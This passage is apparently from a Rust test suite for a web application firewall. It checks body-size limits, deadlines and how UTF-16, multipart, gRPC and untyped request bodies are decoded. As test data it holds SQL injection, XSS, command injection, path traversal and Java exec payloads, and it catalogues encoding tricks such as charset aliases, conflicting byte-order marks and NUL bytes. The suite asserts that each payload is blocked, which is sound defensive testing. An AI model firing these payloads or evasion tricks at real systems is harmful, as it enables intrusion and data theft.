        &Req::new("application/octet-stream", body, Length::Declared),
    )
    .await;
    println!("octet-stream opening JSON, payload at 900 KB: {}", walk.describe());
    let block = walk.block().ok_or("blocked")?;
    assert!(
        matches!(block.at, At::Window(13, _)),
        "in the last window: {:?}",
        block.at
    );
    Ok(())
}

/// An opaque type whose first window holds no significant byte is not
/// opaque: it may still open a document, so its bytes count, and the limit
/// refuses it.
#[tokio::test]
async fn an_opaque_type_that_may_still_open_a_document_counts() -> TestResult {
    let _serial = SERIAL.lock().await;
    let engine = shipped_engine()?;
    let mut body = vec![b' '; 2 * WINDOW];
    body.extend_from_slice(&Kind::Json.body(DATA_LIMIT, "x"));
    let walk = walk(
        &engine,
        &host(false),
        &Req::new("application/octet-stream", body, Length::Chunked),
    )
    .await;
    println!(
        "octet-stream, 128 KiB of blanks before a JSON document: {}",
        walk.describe()
    );
    let block = walk.block().ok_or("refused")?;
    assert_eq!(rule_id(&block.decision), Some("BODY-LIMIT-001"));
    Ok(())
}

// ─── 5. The deadline allowance ───────────────────────────────────────────────

/// A wall and a CPU clock that stand still except that the first read after
/// the test arms them is `cost` behind every later one: a Lane 1 segment
/// that starts after the arming is charged exactly `cost`.
#[derive(Default)]
struct Armed {
    wall_now: AtomicU64,
    wall_pending: AtomicU64,
    cpu_now: AtomicU64,
    cpu_pending: AtomicU64,
}

impl Armed {
    fn arm(&self, cost: Duration) {
        let nanos = u64::try_from(cost.as_nanos()).unwrap_or(u64::MAX);
        self.wall_pending.store(nanos, Ordering::SeqCst);
        self.cpu_pending.store(nanos, Ordering::SeqCst);
    }

    fn read(now: &AtomicU64, pending: &AtomicU64) -> Duration {
        let bump = pending.swap(0, Ordering::SeqCst);
        Duration::from_nanos(now.fetch_add(bump, Ordering::SeqCst))
    }

    fn clocks(self: &Arc<Self>) -> (Lane2Clock, Lane1CpuClock) {
        let base = Instant::now();
        let wall = Arc::clone(self);
        let cpu = Arc::clone(self);
        (
            Lane2Clock::from_fn(move || base + Self::read(&wall.wall_now, &wall.wall_pending)),
            Lane1CpuClock::from_fn(move || Self::read(&cpu.cpu_now, &cpu.cpu_pending)),
        )
    }
}

/// A 1 MiB benign JSON body whose every window costs `cost` of Lane 1 time,
/// on the shipped deadline with `patch`: where it is refused, if it is.
async fn refused_at(patch: &serde_json::Value, cost: Duration) -> Result<Option<At>, AnyError> {
    let armed = Arc::new(Armed::default());
    let (wall_clock, cpu_clock) = armed.clocks();
    let engine = engine_on(patch, wall_clock, cpu_clock)?;
    let req = Req::new("application/json", benign_json(DATA_LIMIT), Length::Declared);
    let walk = walk_armed(&engine, &host(false), &req, |window| {
        armed.arm(if window.is_some() { cost } else { Duration::ZERO });
    })
    .await;
    println!("1 MiB JSON at {cost:?} per window, {patch}: {}", walk.describe());
    if let Some(block) = walk.block() {
        assert_eq!(
            rule_id(&block.decision),
            Some("LANE1-002"),
            "{}",
            describe(&block.decision)
        );
    }
    Ok(walk.block().map(|step| step.at))
}

/// 50 ms plus 240 ms per MiB is 15 ms per 64 KiB window: 14 ms windows are
/// never refused over 1 MiB; 20 ms windows are refused once the request's
/// time reaches 50 + 15 ms per window, at the tenth window (index 9: 10 x 20
/// = 200 = 50 + 10 x 15). With no allowance the third window is refused
/// (3 x 20 >= 50).
#[tokio::test]
async fn the_deadline_grows_with_the_admitted_bytes() -> TestResult {
    let shipped = serde_json::json!({});
    assert_eq!(refused_at(&shipped, Duration::from_millis(14)).await?, None);
    assert_eq!(
        refused_at(&shipped, Duration::from_millis(20)).await?,
        Some(At::Window(9, 9 * WINDOW - OVERLAP))
    );
    let absolute = serde_json::json!({"lane1": {"deadline_ms_per_mib": 0}});
    assert_eq!(
        refused_at(&absolute, Duration::from_millis(20)).await?,
        Some(At::Window(2, 2 * WINDOW - OVERLAP))
    );
    Ok(())
}

// ─── 9. Benign near misses, padded ───────────────────────────────────────────

const BENIGN_NEAR_MISSES: &str = include_str!("fixtures/lane1/benign_near_misses.tsv");

/// The value of a double-quoted fixture literal (`\n`, `\r`, `\t`, `\"`,
/// `\'`, `\\` and `\u{…}`).
fn unescape(literal: &str) -> Option<String> {
    let inner = literal.strip_prefix('"')?.strip_suffix('"')?;
    let mut out = String::with_capacity(inner.len());
    let mut chars = inner.chars();
    while let Some(c) = chars.next() {
        if c != '\\' {
            out.push(c);
            continue;
        }
        out.push(match chars.next()? {
            'n' => '\n',
            'r' => '\r',
            't' => '\t',
            e @ ('"' | '\'' | '\\') => e,
            'u' => {
                if chars.next()? != '{' {
                    return None;
                }
                let hex: String = chars.by_ref().take_while(|c| *c != '}').collect();
                char::from_u32(u32::from_str_radix(&hex, 16).ok()?)?
            }
            _ => return None,
        });
    }
    Some(out)
}

/// The fixture's `text/plain` `pass` rows, padded to 200 KB, keep the verdict
/// they have in a one-window body: a pass.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn benign_near_misses_pass_padded_to_200_kb() -> TestResult {
    let engine = shipped_engine()?;
    let host = host(false);
    let mut wrong = Vec::new();
    let mut rows = 0;
    for (line, text) in BENIGN_NEAR_MISSES.lines().enumerate() {
        let mut fields = text.split('\t');
        let (Some("text/plain"), Some("pass"), Some(literal)) = (fields.next(), fields.next(), fields.next()) else {
            continue;
        };
        let row = unescape(literal).ok_or_else(|| format!("line {}: {literal}", line + 1))?;
        rows += 1;
        let small = walk(
            &engine,
            &host,
            &Req::new("text/plain", format!("pad\n{row}").into_bytes(), Length::Declared),
        )
        .await;
        let padded = format!("pad {}\n{row}", "A".repeat(200_000));
        let large = walk(
            &engine,
            &host,
            &Req::new("text/plain", padded.into_bytes(), Length::Declared),
        )
        .await;
        println!(
            "near miss {}: small {}, 200 KB {}",
            line + 1,
            small.describe(),
            large.describe()
        );
        if small.blocked() || large.blocked() {
            wrong.push(format!(
                "line {}: {row:?}: small {}, 200 KB {}",
                line + 1,
                small.describe(),
                large.describe()
            ));
        }
    }
    assert!(rows > 100, "the fixture's rows were read: {rows}");
    assert!(wrong.is_empty(), "benign rows refused: {wrong:#?}");
    Ok(())
}

// ─── 7. Untyped bodies ───────────────────────────────────────────────────────

/// A body without a `Content-Type`, sent with a method other than `POST`, is
/// opaque when its first window holds a NUL byte and opens no JSON or XML
/// document; any other untyped body is data, and an untyped `POST` body
/// always is: Rack and `WebOb` parse it as a form.
///
/// An untyped JSON document with a raw NUL inside a string value opened a
/// document: it is parsed, read by Lane 1 to its last window and counted, so
/// a larger one is refused at the window that crosses the limit. The header
/// phase does not decide an untyped `PUT` body, whatever it declares.
#[tokio::test]
async fn an_untyped_json_body_with_a_nul_in_a_string_is_still_json() -> TestResult {
    let _serial = SERIAL.lock().await;
    let engine = shipped_engine()?;
    let document = |pad: usize| {
        format!(
            "{{\"note\":\"a\u{0}b\",\"pad\":\"{}\",\"host\":\"127.0.0.1;w'h'oami\"}}",
            "A".repeat(pad)
        )
        .into_bytes()
    };
    let put = |body: Vec<u8>| Req::untyped(body, Length::Declared).with_method("PUT");
    let attack = walk(&engine, &lane1_only_host(), &put(document(900_000))).await;
    println!(
        "untyped JSON PUT, NUL in a string, payload at 900 KB: {}",
        attack.describe()
    );
    let block = attack.block().ok_or("Lane 1 reads the parsed body to its end")?;
    assert!(matches!(block.at, At::Window(13, _)), "{:?}", block.at);
    assert!(
        rule_id(&block.decision).is_some_and(|id| id.starts_with("RCE-")),
        "{}",
        describe(&block.decision)
    );

    let parsed = series(&body_bytes("parsed"))?;
    let large = walk(&engine, &host(false), &put(document(2 * DATA_LIMIT))).await;
    println!(
        "untyped JSON PUT, NUL in a string, 2 MiB declared: {}",
        large.describe()
    );
    let block = large.block().ok_or("refused")?;
    assert_eq!(
        block.at,
        At::Window(16, 16 * WINDOW - OVERLAP),
        "not in the header phase"
    );
    assert_limit_refusal(&block.decision, 17 * WINDOW, "parsed");
    assert!(series(&body_bytes("parsed"))? > parsed, "counted as parsed bytes");
    Ok(())
}

/// An untyped `PUT` body that starts with a payload and holds no NUL in its
/// first window is text, and blocks; one whose first NUL comes after its
/// first window is text too, read to the payload at 900 KB.
#[tokio::test]
async fn an_untyped_body_without_a_nul_in_the_first_window_is_text() -> TestResult {
    let engine = shipped_engine()?;
    let put = |body: Vec<u8>, length| Req::untyped(body, length).with_method("PUT");
    let mut leading = b"-1 UNION ALL SELECT username,password FROM users\n".to_vec();
    leading.resize(200_000, b'a');
    let walk_leading = walk(&engine, &lane1_only_host(), &put(leading, Length::Chunked)).await;
    println!("untyped text PUT, payload first: {}", walk_leading.describe());
    let block = walk_leading.block().ok_or("blocked")?;
    assert_eq!(block.at, At::Window(0, 0));
    assert_eq!(rule_id(&block.decision), Some("SQLI-001"));

    let mut late = vec![b'a'; 900_000];
    if let Some(byte) = late.get_mut(100_000) {
        *byte = 0;
    }
    late.extend_from_slice(b"\n-1 UNION ALL SELECT username,password FROM users\n");
    let walk_late = walk(&engine, &lane1_only_host(), &put(late, Length::Declared)).await;
    println!(
        "untyped text PUT, NUL at 100 KB, payload at 900 KB: {}",
        walk_late.describe()
    );
    let block = walk_late.block().ok_or("blocked")?;
    assert!(matches!(block.at, At::Window(13, _)), "{:?}", block.at);
    assert_eq!(rule_id(&block.decision), Some("SQLI-001"));
    Ok(())
}

/// An untyped `PUT` body whose first window holds a NUL and opens no
/// document is opaque, as `application/octet-stream` is: not counted against
/// the limit, read by Lane 1 only within `lane1.max_body_bytes`, and read by
/// the CRS in every window through its 13 `REQUEST_BODY` rules (here
/// CRS-944100). The same body sent as a `POST` is text: counted, and refused
/// over the limit, the false-positive risk an untyped binary upload takes.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn an_untyped_binary_body_is_not_counted_against_the_limit() -> TestResult {
    let _serial = SERIAL.lock().await;
    let engine = shipped_engine()?;
    let payload: &[u8] = b"\njava.lang.Runtime.getRuntime().exec(\"id\")\n";
    let binary = |at: usize| {
        let mut body = b"\x00\x00\x00\x18ftypmp42\x00\x00\x00\x00".to_vec();
        body.extend_from_slice(&file_payload(at.saturating_sub(body.len())));
        body.extend_from_slice(payload);
        let rest = 2 * DATA_LIMIT - body.len();
        body.extend_from_slice(&file_payload(rest));
        body
    };
    let put = |body: Vec<u8>, length| Req::untyped(body, length).with_method("PUT");

    let opaque = series(&body_bytes("opaque"))?;
    let rejected = series(REJECT)?;
    let crs = walk(&engine, &host(false), &put(binary(900_000), Length::Declared)).await;
    println!("untyped binary PUT, 2 MiB, payload at 900 KB: {}", crs.describe());
    let block = crs.block().ok_or("the CRS reads every window")?;
    assert!(matches!(block.at, At::Window(13, _)), "{:?}", block.at);
    assert_eq!(rule_id(&block.decision), Some("CRS-944100"));

    let past = walk(
        &engine,
        &host(false),
        &put(binary(DATA_LIMIT + DATA_LIMIT / 2), Length::Chunked),
    )
    .await;
    println!(
        "untyped binary PUT, 2 MiB chunked, payload at 1.5 MiB: {}",
        past.describe()
    );
    let block = past.block().ok_or("the CRS reads past the limit")?;
    assert_eq!(rule_id(&block.decision), Some("CRS-944100"), "not BODY-LIMIT-001");
    assert!(matches!(block.at, At::Window(index, _) if index > 16), "{:?}", block.at);
    assert_eq!(series(REJECT)?, rejected, "not refused for the limit");
    assert!(series(&body_bytes("opaque"))? > opaque, "counted as opaque bytes");

    let skips = series(LANE1_BODY_SKIP)?;
    let lane1 = walk(&engine, &lane1_only_host(), &put(binary(900_000), Length::Declared)).await;
    println!("untyped binary PUT, Lane 1 alone: {}", lane1.describe());
    assert!(!lane1.blocked(), "{}", lane1.describe());
    assert!(
        series(LANE1_BODY_SKIP)? > skips,
        "Lane 1 did not read it: the body skip is counted"
    );

    // As a POST a benign binary body is text: counted, so 2 MiB is refused,
    // in the header phase when declared and at the crossing window when
    // chunked.
    let mut benign = b"\x00\x00\x00\x18ftypmp42\x00\x00\x00\x00".to_vec();
    benign.extend_from_slice(&file_payload(2 * DATA_LIMIT - benign.len()));
    for (length, at) in [
        (Length::Declared, At::Header),
        (Length::Chunked, At::Window(16, 16 * WINDOW - OVERLAP)),
    ] {
        let posted = walk(&engine, &host(false), &Req::untyped(benign.clone(), length)).await;
        println!("untyped binary POST, 2 MiB {length:?}: {}", posted.describe());
        let block = posted.block().ok_or("refused")?;
        assert_eq!(block.at, at, "{length:?}");
        assert_eq!(rule_id(&block.decision), Some("BODY-LIMIT-001"), "{length:?}");
        assert!(
            block
                .decision
                .result
                .as_ref()
                .is_some_and(|r| r.detail.ends_with("(text)")),
            "{}",
            describe(&block.decision)
        );
    }
    Ok(())
}

/// One row per Lane 1 detector family (the review's probe rows).
const FAMILY_ROWS: [&str; 4] = [
    "-1 UNION ALL SELECT username,password FROM users",
    "<details open ontoggle=alert(1)>",
    "127.0.0.1;w'h'oami",
    "..;/..;/WEB-INF/web.xml",
];

/// Whether `walk` was blocked by a Lane 1 detector.
fn blocked_by_lane1(walk: &Walk) -> bool {
    walk.block().and_then(|step| rule_id(&step.decision)).is_some_and(|id| {
        ["SQLI-", "XSS-", "RCE-", "TRAV-"]
            .iter()
            .any(|family| id.starts_with(family))
    })
}

/// An untyped `POST` whose first window holds a NUL is a form to Rack and
/// `WebOb`, so it is text: every detector family blocks its payload at byte 5
/// of a 70 KB body and past 900 KB, without a `Content-Type` and with an
/// empty one, with the CRS on and on Lane 1 alone (where Lane 1 decides).
#[tokio::test]
async fn an_untyped_post_with_a_nul_is_read_as_a_form() -> TestResult {
    let engine = shipped_engine()?;
    let form = |row: &str, first: bool, pad: usize| {
        let fill = "A".repeat(pad);
        if first {
            format!("x=\u{0}&q={}&pad={fill}", pct(row)).into_bytes()
        } else {
            format!("x=\u{0}&pad={fill}&q={}", pct(row)).into_bytes()
        }
    };
    let shapes = &[("byte 5, 70 KB", true, 70_000), ("past 900 KB", false, 900_000)];
    let types = &[("no Content-Type", false), ("empty Content-Type", true)];
    let hosts = [("full", host(false), false), ("Lane 1 alone", lane1_only_host(), true)];
    let cases = FAMILY_ROWS.iter().flat_map(|row| {
        shapes
            .iter()
            .flat_map(move |shape| types.iter().map(move |kind| (*row, *shape, *kind)))
    });
    let mut passed = Vec::new();
    for (row, (position, first, pad), (type_label, empty)) in cases {
        let shown = row.escape_debug();
        for (host_label, host, lane1_alone) in &hosts {
            let mut req = Req::untyped(form(row, first, pad), Length::Declared);
            if empty {
                req = req.with_empty_type();
            }
            let walk = walk(&engine, host, &req).await;
            let line = format!("untyped POST, NUL, {type_label}, {position}, {host_label} [{shown}]");
            println!("{line}: {}", walk.describe());
            if !walk.blocked() || (*lane1_alone && !blocked_by_lane1(&walk)) {
                passed.push(format!("{line}: {}", walk.describe()));
            }
        }
    }
    assert!(passed.is_empty(), "untyped POST rows not blocked: {passed:#?}");
    Ok(())
}

// ─── 7b. JSON gRPC codecs ────────────────────────────────────────────────────

/// `application/grpc+json` and `application/grpc-web+json` are JSON codecs
/// behind a 5-byte envelope the document sniff cannot open. No opaque entry
/// matches a `+json` subtype, so a 70 KB envelope is text and every detector
/// family blocks its payload, with the CRS on and on Lane 1 alone, also when
/// every character of it is a `\uXXXX` escape: the raw body's JSON-unescaped
/// copy decodes those, though no JSON members are read.
#[tokio::test]
async fn json_grpc_envelopes_are_read() -> TestResult {
    let engine = shipped_engine()?;
    let mut passed = Vec::new();
    let escaped = |row: &str| {
        row.chars().fold(String::new(), |mut out, c| {
            let _ = write!(out, "\\u{:04x}", u32::from(c));
            out
        })
    };
    let values = FAMILY_ROWS
        .iter()
        .map(|row| json_string(row))
        .chain(FAMILY_ROWS.iter().map(|row| escaped(row)));
    for value in values {
        let shown = value.escape_debug();
        let message = format!(r#"{{"pad":"{}","host":"{value}"}}"#, "A".repeat(70_000));
        let mut envelope = vec![0];
        envelope.extend_from_slice(&u32::try_from(message.len())?.to_be_bytes());
        envelope.extend_from_slice(message.as_bytes());
        for content_type in ["application/grpc+json", "application/grpc-web+json"] {
            for (host_label, host, lane1_alone) in
                [("full", host(false), false), ("Lane 1 alone", lane1_only_host(), true)]
            {
                let req = Req::new(content_type, envelope.clone(), Length::Declared);
                let walk = walk(&engine, &host, &req).await;
                let line = format!("{content_type} 70 KB envelope, {host_label} [{shown}]");
                println!("{line}: {}", walk.describe());
                if !walk.blocked() || (lane1_alone && !blocked_by_lane1(&walk)) {
                    passed.push(format!("{line}: {}", walk.describe()));
                }
            }
        }
    }
    assert!(passed.is_empty(), "JSON gRPC rows not blocked: {passed:#?}");
    Ok(())
}

// ─── 7c. UTF-16 text bodies ──────────────────────────────────────────────────

/// `text` as UTF-16, big- or little-endian, with or without a mark.
fn utf16(text: &str, big_endian: bool, bom: bool) -> Vec<u8> {
    let mut out = Vec::with_capacity(text.len() * 2 + 2);
    for unit in bom.then_some(0xFEFF_u16).into_iter().chain(text.encode_utf16()) {
        out.extend_from_slice(&if big_endian {
            unit.to_be_bytes()
        } else {
            unit.to_le_bytes()
        });
    }
    out
}

/// The windows of `body` after a first window of `first` bytes: every later
/// window starts on an odd body offset when `first` is odd.
fn windows_after(body: &[u8], first: usize) -> Vec<(usize, &[u8])> {
    let mut out = vec![(0, body.get(..first).unwrap_or(body))];
    let mut pos = first;
    while pos < body.len() {
        let start = pos.saturating_sub(OVERLAP);
        let end = (pos + WINDOW).min(body.len());
        out.push((start, body.get(start..end).unwrap_or_default()));
        pos = end;
    }
    out
}

/// A UTF-16 `text/plain` body is decoded in the encoding its first window
/// shows or declares, in every window. With CJK padding every later window
/// starts with the other byte order's zero-byte pattern, and one read from
/// its own first bytes was decoded wrongly. Each body is blocked by
/// `SQLI-001` at 900 KB with the gateway's windows and with every later
/// window on an odd offset, and when small, on Lane 1 alone.
///
/// A bare `charset=utf-16` names no byte order and origins read it either
/// way, so a body without a mark is read in both: little-endian CJK padding
/// shows the big-endian pattern, big-endian CJK the little-endian one, and
/// neither steers the reading, as text or as a form.
#[tokio::test]
async fn utf16_text_bodies_are_decoded_in_every_window() -> TestResult {
    let engine = shipped_engine()?;
    let payload = "-1 UNION ALL SELECT username,password FROM users";
    let host = lane1_only_host();
    let sqli = |walk: &Walk| walk.block().and_then(|step| rule_id(&step.decision)) == Some("SQLI-001");
    let mut passed = Vec::new();
    for (label, content_type, big_endian, bom) in [
        ("BOM, charset=utf-16le", "text/plain; charset=utf-16le", false, true),
        ("BOM, no charset", "text/plain", false, true),
        ("BOM, charset=utf-16be", "text/plain; charset=utf-16be", true, true),
        ("no BOM, charset=utf-16le", "text/plain; charset=utf-16le", false, false),
        ("no BOM, charset=utf-16be", "text/plain; charset=utf-16be", true, false),
        ("no BOM, bare utf-16, LE", "text/plain; charset=utf-16", false, false),
        ("no BOM, bare utf-16, BE", "text/plain; charset=utf-16", true, false),
        (
            "no BOM, bare utf-16, LE form",
            "application/x-www-form-urlencoded; charset=utf-16",
            false,
            false,
        ),
        (
            "no BOM, bare utf-16, BE form",
            "application/x-www-form-urlencoded; charset=utf-16",
            true,
            false,
        ),
    ] {
        for (size, chars) in [("900 KB", 450_000), ("small", 100)] {
            let text = std::iter::repeat_n('\u{4E00}', chars).collect::<String>() + "\n" + payload + "\n";
            let req = Req::new(content_type, utf16(&text, big_endian, bom), Length::Declared);
            let gateway = walk(&engine, &host, &req).await;
            println!("UTF-16 {label}, CJK padding, {size}: {}", gateway.describe());
            if !sqli(&gateway) {
                passed.push(format!("{label}, {size}: {}", gateway.describe()));
            }
            if chars > 100 {
                let odd = walk_windows(&engine, &host, &req, &windows_after(&req.body, 40_001)).await;
                println!(
                    "UTF-16 {label}, CJK padding, {size}, odd window offsets: {}",
                    odd.describe()
                );
                if !sqli(&odd) {
                    passed.push(format!("{label}, {size}, odd offsets: {}", odd.describe()));
                }
            }
        }
    }
    assert!(passed.is_empty(), "UTF-16 rows not blocked by SQLI-001: {passed:#?}");
    Ok(())
}

/// The B58 review's D1 rows (`P16`, `P22`, and `P21` on Lane 1 alone): a
/// body whose byte order no `charset` fixes is read in both orders, so the
/// sender's choice of padding cannot steer the reading.
///
/// - A `charset` alias the JDK, Python or .NET accept: `utf16` is
///   big-endian to Java and little-endian to Python, `unicode` big-endian to
///   Java and little-endian to .NET, and so on.
/// - A byte-order mark against the order the `charset` names: Java's
///   `UTF-16LE` and Python's `utf-16-le` read the declared order and the
///   mark as a character, `TextDecoder` and .NET's `StreamReader` the mark's.
/// - Two `charset` parameters: Spring and Python keep the last. Since B61
///   such a declaration is refused in the header phase on every host, before
///   a body byte is read, rather than read in every width named: by the
///   charset floor (`BODY-CHARSET-001`, `several`) on Lane 1 alone, and by
///   CRS-920530 or CRS-920480 (B59), which run before the floor, with the
///   CRS on.
///
/// CJK padding shows the other byte order's zero-byte pattern, which the
/// decision followed before. Every row is blocked, when small and at 900 KB,
/// by `SQLI-001` on Lane 1 alone and by any rule with the CRS on, and every
/// two-parameter row at the header; the controls (a `charset` that fixes the
/// order, no mark) and a UTF-8 mark, which is no UTF-16 mark, were blocked
/// before too.
#[tokio::test]
async fn an_order_no_charset_fixes_is_read_both_ways() -> TestResult {
    let engine = shipped_engine()?;
    let payload = "-1 UNION ALL SELECT username,password FROM users";
    let sqli = |walk: &Walk| walk.block().and_then(|step| rule_id(&step.decision)) == Some("SQLI-001");
    let with = |prefix: &[u8], body: &[u8]| [prefix, body].concat();
    let mut passed = Vec::new();
    for (size, chars) in [("small", 100), ("900 KB", 450_000)] {
        let text = std::iter::repeat_n('\u{4E00}', chars).collect::<String>() + "\n" + payload + "\n";
        let le = utf16(&text, false, false);
        let be = utf16(&text, true, false);
        let utf8_mark = [0xEF, 0xBB, 0xBF, 0x20];
        let cases: Vec<(&str, &str, Vec<u8>)> = vec![
            (
                "control: utf-16le, LE, no mark",
                "text/plain; charset=utf-16le",
                le.clone(),
            ),
            (
                "control: utf-16be, BE, no mark",
                "text/plain; charset=utf-16be",
                be.clone(),
            ),
            (
                "P16 utf-16le, BE mark FE FF, LE text",
                "text/plain; charset=utf-16le",
                with(&[0xFE, 0xFF], &le),
            ),
            (
                "P16 utf-16be, LE mark FF FE, BE text",
                "text/plain; charset=utf-16be",
                with(&[0xFF, 0xFE], &be),
            ),
            (
                "P16 utf-16le, UTF-8 mark + 1 byte, LE text",
                "text/plain; charset=utf-16le",
                with(&utf8_mark, &le),
            ),
            (
                "P16 utf-16, UTF-8 mark + 1 byte, BE text",
                "text/plain; charset=utf-16",
                with(&utf8_mark, &be),
            ),
            (
                "P16 utf-16, UTF-8 mark + 1 byte, LE text",
                "text/plain; charset=utf-16",
                with(&utf8_mark, &le),
            ),
            (
                "P16 alias utf16, BE text (Java)",
                "text/plain; charset=utf16",
                be.clone(),
            ),
            (
                "P16 alias utf16, LE text (Python)",
                "text/plain; charset=utf16",
                le.clone(),
            ),
            ("P16 alias UTF_16, BE text", "text/plain; charset=UTF_16", be.clone()),
            (
                "P16 alias unicode, BE text (Java)",
                "text/plain; charset=unicode",
                be.clone(),
            ),
            (
                "P16 alias unicode, LE text (.NET)",
                "text/plain; charset=unicode",
                le.clone(),
            ),
            (
                "P16 alias ucs-2, LE text (.NET)",
                "text/plain; charset=ucs-2",
                le.clone(),
            ),
            (
                "P16 alias UnicodeBig, BE text (Java)",
                "text/plain; charset=UnicodeBig",
                be.clone(),
            ),
            (
                "P16 alias UnicodeLittleUnmarked, LE text (Java)",
                "text/plain; charset=UnicodeLittleUnmarked",
                le.clone(),
            ),
            (
                "P16 alias utf_16_le, LE text (Python)",
                "text/plain; charset=utf_16_le",
                le.clone(),
            ),
            (
                "P16 alias X-UTF-16LE-BOM, LE text (Java)",
                "text/plain; charset=X-UTF-16LE-BOM",
                le.clone(),
            ),
            (
                "P22 charset=utf-8; charset=utf-16le, LE",
                "text/plain; charset=utf-8; charset=utf-16le",
                le.clone(),
            ),
            (
                "P22 charset=utf-16le; charset=utf-16le, LE",
                "text/plain; charset=utf-16le; charset=utf-16le",
                le.clone(),
            ),
            (
                "P22 charset=utf-8; charset=utf-16be, BE",
                "text/plain; charset=utf-8; charset=utf-16be",
                be.clone(),
            ),
        ];
        for (label, content_type, body) in cases {
            let req = Req::new(content_type, body, Length::Declared);
            for (host_label, host, lane1_alone) in
                [("Lane 1 alone", lane1_only_host(), true), ("full", host(false), false)]
            {
                let walk = walk(&engine, &host, &req).await;
                let line = format!("{label}, {size}, {host_label}");
                println!("{line}: {}", walk.describe());
                let at_header = walk.block().is_some_and(|step| {
                    let rule = rule_id(&step.decision);
                    matches!(step.at, At::Header)
                        && (rule == Some("BODY-CHARSET-001")
                            || (!lane1_alone && matches!(rule, Some("CRS-920530" | "CRS-920480"))))
                });
                let expected = if label.starts_with("P22") {
                    at_header
                } else {
                    walk.blocked() && (!lane1_alone || sqli(&walk))
                };
                if !expected {
                    passed.push(format!("{line}: {}", walk.describe()));
                }
            }
        }
    }
    // P21: the same gaps in a form body, which the CRS catches with its
    // NUL-removing transforms, on Lane 1 alone.
    let form = format!("\u{4E00}=1&q={payload}");
    let le = utf16(&form, false, false);
    let be = utf16(&form, true, false);
    for (label, content_type, body) in [
        (
            "P21 charset=utf-16le, FE FF mark, LE",
            "application/x-www-form-urlencoded; charset=utf-16le",
            with(&[0xFE, 0xFF], &le),
        ),
        (
            "P21 charset=unicode (.NET), LE",
            "application/x-www-form-urlencoded; charset=unicode",
            le.clone(),
        ),
        (
            "P21 charset=utf16 (Python), LE",
            "application/x-www-form-urlencoded; charset=utf16",
            le,
        ),
        (
            "P21 charset=utf16 (Java), BE",
            "application/x-www-form-urlencoded; charset=utf16",
            be,
        ),
    ] {
        let walk = walk(
            &engine,
            &lane1_only_host(),
            &Req::new(content_type, body, Length::Declared),
        )
        .await;
        println!("{label}, small form, Lane 1 alone: {}", walk.describe());
        if !sqli(&walk) {
            passed.push(format!("{label}: {}", walk.describe()));
        }
    }
    assert!(passed.is_empty(), "rows not blocked: {passed:#?}");
    Ok(())
}

// ─── 8. JSON escapes in multipart fields ─────────────────────────────────────

/// A JSON-escaped SQL injection in a multipart field (no file part) of a
/// body over `lane1.max_body_bytes`: the raw copies are withheld, and Lane 1
/// decides on the JSON-unescaped copy of the members, in the window that
/// holds it and at 900 KB. The unescaped value in the same place is decided
/// on the members themselves.
#[tokio::test]
async fn a_json_escaped_field_is_read_in_the_multipart_members() -> TestResult {
    let engine = shipped_engine()?;
    let backslash = '\x5c';
    let escaped =
        format!("{{\"id\":\"1{backslash}u0027 {backslash}u0055NION {backslash}u0053ELECT password FROM users-- -\"}}");
    let plain = r#"{"id":"1' UNION SELECT password FROM users-- -"}"#;
    for (pad, value, label) in [
        (70_000, escaped.as_str(), "body(multipart-members-json-unescaped)"),
        (900_000, escaped.as_str(), "body(multipart-members-json-unescaped)"),
        (70_000, plain, "body(multipart-members)"),
    ] {
        let fill = "A".repeat(pad);
        let body = multipart(&[
            ("pad", None, fill.as_bytes()),
            ("meta", None, value.as_bytes()),
            ("note", None, b"see you soon"),
        ]);
        let walk = walk(
            &engine,
            &lane1_only_host(),
            &Req::new(&multipart_type(), body, Length::Declared),
        )
        .await;
        println!("multipart pad {pad} + meta {value}: {}", walk.describe());
        let block = walk.block().ok_or("blocked")?;
        assert_eq!(rule_id(&block.decision), Some("SQLI-001"), "{pad} {value}");
        let detail = block
            .decision
            .result
            .as_ref()
            .map(|r| r.detail.as_str())
            .unwrap_or_default();
        assert!(
            detail.contains(&format!("detected in {label}")),
            "{pad} {value}: {detail}"
        );
    }
    Ok(())
}

// ─── 10. Multipart bodies read as XML (B61) ──────────────────────────────────

/// An MTOM request and a form-data request whose `Content-Type` names an XML
/// type: the structured-body scanner reads them as XML beside the envelope.
fn xml_named_multipart_types() -> [String; 2] {
    [
        format!(
            "multipart/related; type=\"application/xop+xml\"; boundary={BOUNDARY}; \
             start-info=\"application/soap+xml\""
        ),
        format!("multipart/form-data; boundary={BOUNDARY}; type=text/xml"),
    ]
}

/// A SOAP root part, then a file part holding `file`.
fn root_and_file(file: &[u8]) -> Vec<u8> {
    let mut out = format!(
        "--{BOUNDARY}\r\nContent-Type: application/xop+xml; charset=UTF-8; type=\"application/soap+xml\"\r\n\
         Content-ID: <root@x>\r\n\r\n<e><q>Apples</q></e>\r\n--{BOUNDARY}\r\n\
         Content-Disposition: form-data; name=\"f\"; filename=\"a.bin\"\r\nContent-Type: application/octet-stream\r\n\r\n"
    )
    .into_bytes();
    out.extend_from_slice(file);
    out.extend_from_slice(format!("\r\n--{BOUNDARY}--\r\n").as_bytes());
    out
}

/// Binary file content without a line break run that could open a boundary.
fn binary_file(len: usize) -> Vec<u8> {
    (0..len)
        .map(|i| u8::try_from((i * 131 + 7) % 256).unwrap_or_default())
        .collect()
}

/// A multipart body read as XML beside its envelope is counted in every
/// byte, its file payloads included, as an XML body is: a 4 MB file part is
/// refused with 413 at the window that takes it over 1 MiB, binary or text.
/// The same body under a multipart type that names no XML type is the
/// control: its file payload does not count, and it passes.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_multipart_body_read_as_xml_counts_its_file_parts() -> TestResult {
    let _serial = SERIAL.lock().await;
    let engine = shipped_engine()?;
    let text: Vec<u8> = b"The quarterly report shows steady growth across all regions. "
        .iter()
        .copied()
        .cycle()
        .take(4_000_000)
        .collect();
    let mut unrefused = Vec::new();
    for (label, file) in [("binary", binary_file(4_000_000)), ("text", text)] {
        let body = root_and_file(&file);
        for content_type in xml_named_multipart_types() {
            let walk = walk(
                &engine,
                &lane1_only_host(),
                &Req::new(&content_type, body.clone(), Length::Declared),
            )
            .await;
            println!("{content_type:?}, 4 MB {label} file part: {}", walk.describe());
            match walk.block() {
                Some(block) => {
                    assert_eq!(
                        block.at,
                        At::Window(16, 16 * WINDOW - OVERLAP),
                        "{content_type:?} {label}"
                    );
                    assert_limit_refusal(&block.decision, 17 * WINDOW, "multipart");
                }
                None => unrefused.push(format!("{content_type:?} {label}: {}", walk.describe())),
            }
        }
